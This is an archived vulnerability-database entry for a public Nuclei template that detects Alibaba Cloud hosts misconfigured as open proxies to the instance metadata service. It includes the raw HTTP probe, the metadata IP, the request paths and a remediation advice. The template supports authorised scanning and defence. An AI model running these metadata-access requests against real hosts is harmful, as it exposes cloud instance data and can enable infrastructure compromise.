---
title: 'metadata-service-alibaba: Alibaba Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Metadata Service Alibaba
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-alibaba.yaml
biupoc_url: https://poc.biu.life/ti/BeNm1kpeqwonETTANppoqQvylBctv0r_uLhwUFk0KaDP8BkJll3K8y8dkjXe4AEg_mZlqV_u-ixnyEj5DAeVXt-P
references:
- https://www.alibabacloud.com/blog/alibaba-cloud-ecs-metadata-user-data-and-dynamic-data_594351
- https://docs.cloud-init.io/en/latest/reference/datasources/aliyun.html
- https://github.com/denverdino/aliyun-mock-metadata
- https://gist.github.com/jhaddix/78cece26c91c6263653f31ba453e273b
- https://help.aliyun.com/zh/ecs/user-guide/view-instance-metadata/
- https://www.alibabacloud.com/help/en/dms/product-overview/metadata
- https://projectdiscovery.io/blog/alibaba-cloud-nuclei-templates-v10-1-1-2
- https://stackoverflow.com/questions/54687677/how-to-get-the-instance-id-from-within-an-ecs-instance
---

# metadata-service-alibaba: Alibaba Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BeNm1kpeqwonETTANppoqQvylBctv0r_uLhwUFk0KaDP8BkJll3K8y8dkjXe4AEg_mZlqV_u-ixnyEj5DAeVXt-P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metadata Service Alibaba
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Alibaba host is configured as a proxy which allows access to the metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-alibaba

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Alibaba Metadata Service Check
  author: sullo,pwnhxl
  severity: critical
  description: The Alibaba host is configured as a proxy which allows access to the metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://www.alibabacloud.com/help/doc-detail/108460.htm
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 4
  tags: exposure,config,alibaba,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/{{path}} HTTP/1.1
        Host: {{hostval}}

    payloads:
      hostval:
        - alibaba.oast.pro
        - 100.100.100.200
      path:
        - latest/dynamic/instance-identity/document
        - 2016-01-01/dynamic/instance-identity/document
    attack: clusterbomb

    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - '"serial-number"'
          - '"zone-id":"'
        condition: and
# digest: 4b0a00483046022100f6184adaee9902df1db62cc17e9dab23188d8343aca3417a81f0b97f7d0d734f022100cd0831decfe511d8c6eb357929cbadd2356df54bc6b6afbea155ea1e5c39d903:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-alibaba-alibaba-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-alibaba-alibaba-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-alibaba.yaml
- https://www.alibabacloud.com/blog/alibaba-cloud-ecs-metadata-user-data-and-dynamic-data_594351
- https://docs.cloud-init.io/en/latest/reference/datasources/aliyun.html
- https://github.com/denverdino/aliyun-mock-metadata
- https://gist.github.com/jhaddix/78cece26c91c6263653f31ba453e273b
- https://help.aliyun.com/zh/ecs/user-guide/view-instance-metadata/
- https://www.alibabacloud.com/help/en/dms/product-overview/metadata
- https://projectdiscovery.io/blog/alibaba-cloud-nuclei-templates-v10-1-1-2
- https://stackoverflow.com/questions/54687677/how-to-get-the-instance-id-from-within-an-ecs-instance
